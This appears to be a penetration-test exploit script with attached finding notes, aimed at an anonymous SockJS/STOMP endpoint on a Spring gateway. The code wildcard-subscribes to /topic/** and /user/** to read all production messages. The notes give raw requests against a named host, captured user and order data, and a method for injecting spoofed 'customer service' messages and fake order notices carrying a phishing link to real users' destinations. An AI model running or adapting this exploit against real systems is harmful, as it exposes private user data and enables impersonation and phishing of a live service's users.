#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
SockJS(xhr-polling/eventsource) + STOMP 1.1 匿名客户端
场景：Spring 网关的游客通道（同一实例可有多个挂载：/websocket/public、/chat/public ...），
      通配订阅 /topic/**、/user/topic/**、/user/** 读取全量业务消息，并可向任意 destination 发送。

用法:
    python3 acemd_sockjs_stomp_anon.py http://<HOST>            # 默认 MOUNT=/websocket/public，订阅 60s
    MOUNT=/chat/public python3 acemd_sockjs_stomp_anon.py http://<HOST>
    python3 acemd_sockjs_stomp_anon.py http://<HOST> pub        # 并额外发一条唯一 marker 消息

判据（缺一不成立）:
    1) {BASE}/info -> {"websocket":true,"origins":["*:*"]}
    2) eventsource?uuid=<rnd> -> "data: o"（去 uuid -> 401 协议失效，说明闸门只认这个参数）
    3) CONNECT 后事件流收到 a["CONNECTED..."]
    4) SUBSCRIBE /topic/** 后 30s 内收到真实 MESSAGE（只 CONNECT 成功不算）
"""
import json
import os
import random
import string
import sys
import threading
import time

import requests

BASE = (sys.argv[1] if len(sys.argv) > 1 else "http://127.0.0.1").rstrip("/")
MOUNT = os.environ.get("MOUNT", "/websocket/public")   # 第二挂载实测为 /chat/public
DO_PUB = len(sys.argv) > 2 and sys.argv[2] == "pub"
SESS = "".join(random.choices(string.ascii_lowercase + string.digits, k=8))
UUID = "artex" + str(int(time.time()))
ORIGIN = "https://evil.example"
P = "%s%s/000/%s" % (BASE, MOUNT, SESS)
HDR = {"Origin": ORIGIN, "Content-Type": "application/json;charset=UTF-8"}

s = requests.Session()
s.trust_env = False          # 关键：不走系统代理，否则拿到代理页导致假阴性


def frame(cmd, headers=None, body=""):
    out = cmd + "\n"
    for k, v in (headers or {}).items():
        out += "%s:%s\n" % (k, v)
    return out + "\n" + body + "\x00"


def send(frames):
    return s.post(P + "/xhr_send", params={"uuid": UUID},
                  data=json.dumps(frames), headers=HDR, timeout=20)


def reader():
    r = s.get(P + "/eventsource", params={"uuid": UUID},
              headers={"Origin": ORIGIN}, stream=True, timeout=300)
    print("[*] eventsource status=%s ct=%s" % (r.status_code, r.headers.get("content-type")))
    for line in r.iter_lines(decode_unicode=True):
        if not line or not line.startswith("data:"):
            continue
        payload = line[5:].strip()
        if payload in ("o", "h"):
            print("[*] %s" % ("open" if payload == "o" else "heartbeat"))
            continue
        if payload.startswith("a"):
            try:
                msgs = json.loads(payload[1:])
            except Exception:
                print("[raw] %s" % payload[:300]); continue
            for m in msgs:
                print("[MESSAGE] %s" % m.replace("\x00", "<NUL>")[:800])
        elif payload.startswith("c"):
            print("[!] closed %s" % payload); break


def main():
    t = threading.Thread(target=reader, daemon=True)
    t.start()
    time.sleep(2)                                  # 让 eventsource 先建会话

    r = send([frame("CONNECT", {"accept-version": "1.1,1.0",
                                "heart-beat": "0,0",
                                "host": "x"})])
    print("[*] CONNECT ->", r.status_code, "|", r.text[:200])
    time.sleep(1)

    for i, d in enumerate(("/topic/**", "/user/topic/**", "/user/**")):
        r = send([frame("SUBSCRIBE", {"id": "s%d" % i, "destination": d})])
        print("[*] SUBSCRIBE %s ->" % d, r.status_code, "|", r.text[:200])

    if DO_PUB:
        marker = "ARTEX_marker_%d" % int(time.time())
        body = json.dumps({"orderId": "9999999999999999999",
                           "uidFrom": "ARTEX", "content": marker})
        r = send([frame("SEND",
                        {"destination": "/topic/reply/9999999999999999999",
                         "content-type": "application/json",
                         "content-length": str(len(body.encode()))},
                        body)])
        print("[*] SEND injected %s -> %s" % (marker, r.status_code))

    try:
        for _ in range(60):
            time.sleep(1)
    except KeyboardInterrupt:
        pass
    print("[*] done")


if __name__ == "__main__":
    main()

# ============================================================================
# 第二挂载 /chat/public（finding 758，与 /websocket/public 同 broker、独立对外）
# 2026-11-19 实测 HTTP 原文，可直接复制成 curl：
#
# 1) 端点与 Origin 策略
# GET http://acemd.vadkm2am94map.com/chat/public/info HTTP/1.1
# Host: acemd.vadkm2am94map.com
#   -> 200 application/json;charset=UTF-8
#   {"entropy":-1264551507,"origins":["*:*"],"cookie_needed":true,"websocket":true}
#
# 2) 任意 uuid 建立匿名 SockJS 长轮询会话（无 401 协议闸门）
# GET http://HOST/chat/public/000/ab12cd34ef/eventsource?uuid=artex123456
# Origin: https://evil.example      Accept: text/event-stream
#   -> 200 text/event-stream;charset=UTF-8     首帧 data: o
#
# 3) STOMP CONNECT 匿名成功
# POST http://HOST/chat/public/000/ab12cd34ef/xhr_send?uuid=artex123456
# Content-Type: application/json;charset=UTF-8
# ["CONNECT\naccept-version:1.1,1.0\nheart-beat:0,0\nhost:x\n\n\u0000"]
#   -> 204，事件流回 a["CONNECTED\nversion:1.1\nheart-beat:0,0\n\n\u0000"]
#
# 4) 通配订阅，读生产消息
# POST 同路径
# ["SUBSCRIBE\nid:s0\ndestination:/topic/**\n\n\u0000",
#  "SUBSCRIBE\nid:s1\ndestination:/user/topic/**\n\n\u0000",
#  "SUBSCRIBE\nid:s2\ndestination:/user/**\n\n\u0000"]
#   -> 204；40s 收 113 条 MESSAGE：
#      /user/topic/order-notice/{id}:54  /user/topic/reply/{id}:28  /topic/reply/{id}:31
#   另一窗口 /user/** 30s 收 91 条：
#      /user/{uid}/topic/order-notice/{id}:57  /user/{uid}/topic/reply/{id}:32  /user/{uid}/topic/notice-overall:2
#
# 5) 样例消息（昵称脱敏）
# {"content":"您有一笔新的订单，金额为79元，请尽快接单！","uidFrom":"250117773674",
#  "nameFrom":"<昵称>","path":"orderDetail",
#  "url":"/order_detail?orderSn=<orderSn>&amount=79&status=0", ...}
#
# 6) 变体：不带 Origin 头同样 CONNECTED，30s 收 99 帧 -> Origin 不校验
# 7) 变体：经 h2 网关 AES 信封内层 path=/chat/public/info -> 200 同构 JSON，
#    说明该挂载在 h2 网关下游同样可达（外层 URL 只是门面，内层 path 决定路由）
# ============================================================================

# ============================================================================
# 补充：匿名 SEND 注入到「真实用户目的地」的双会话取证（finding 766）
# 2026-11-19 09:14-09:19 UTC 实测，两个自控 SockJS 会话 A/B，零账号。
#
# 判据：B 侧 204 且 A 的事件流「逐字」收到 MESSAGE（destination 与 body 一致）。
#       只看到 204 = 假阳性，服务端接受帧不等于投递成功。
#
# A = 受害端（订阅真实用户目的地），B = 攻击端：
#   POST {BASE}/000/<sessA>/xhr_send?uuid=<uA>
#   ["SUBSCRIBE\nid:v0\ndestination:/user/topic/reply/<uid>\n\n\u0000"]
#
#   B 先 CONNECT，再：
#   ["SEND\ndestination:/user/topic/reply/<uid>\ncontent-type:application/json\n\n
#     {\"uidFrom\":\"NO.001\",\"nameFrom\":\"客服\",\"content\":\"<marker>\"}\u0000",
#    "SEND\ndestination:/topic/order-notice/<uid>\ncontent-type:application/json\n\n
#     {\"content\":\"您有一笔新的订单，金额为999元，请尽快接单！\",\"nameFrom\":\"客服\",
#      \"path\":\"orderDetail\",\"url\":\"https://evil.example/x\"}\u0000"]
#
# 实测结果：两次 204；A 事件流收到
#   MESSAGE destination:/user/topic/reply/ARTEX9441 {... "content":"ARTEX-LIT-1795079830"}
#   MESSAGE destination:/topic/order-notice/ARTEX9441 {... "url":"https://evil.example/x"}
#
# 跨端点共用 broker：/websocket/public 订阅 /topic/** 的会话收到从 /chat/public
#   SEND 的 /topic/reply/ARTEXWS01 帧（cross-endpoint delivery = True）。
#
# 真实用户目的地来源：60s 生产帧 destination 形如
#   /user/240613058267/topic/reply/1179471057849942016
#   /user/<uid>/topic/order-notice/<orderId>
#   -> 直接照抄即可，uid 可从同一 feed 批量提取。
#
# 持久性：注入 marker 后 GET /<tenant>/service/message/tourists/history?uidFrom=NO.001
#   3 页 x 50 条均未命中 -> broker 级瞬态推送，不落业务库；
#   若要主张"数据篡改"必须另找 REST 写通道。
#
# 证伪条件：第二自控会话收不到 SEND 帧 / 跨端点收不到 / 生产帧中不存在
#   /user/<uid>/topic/* 目的地，则本结论不成立。
# ============================================================================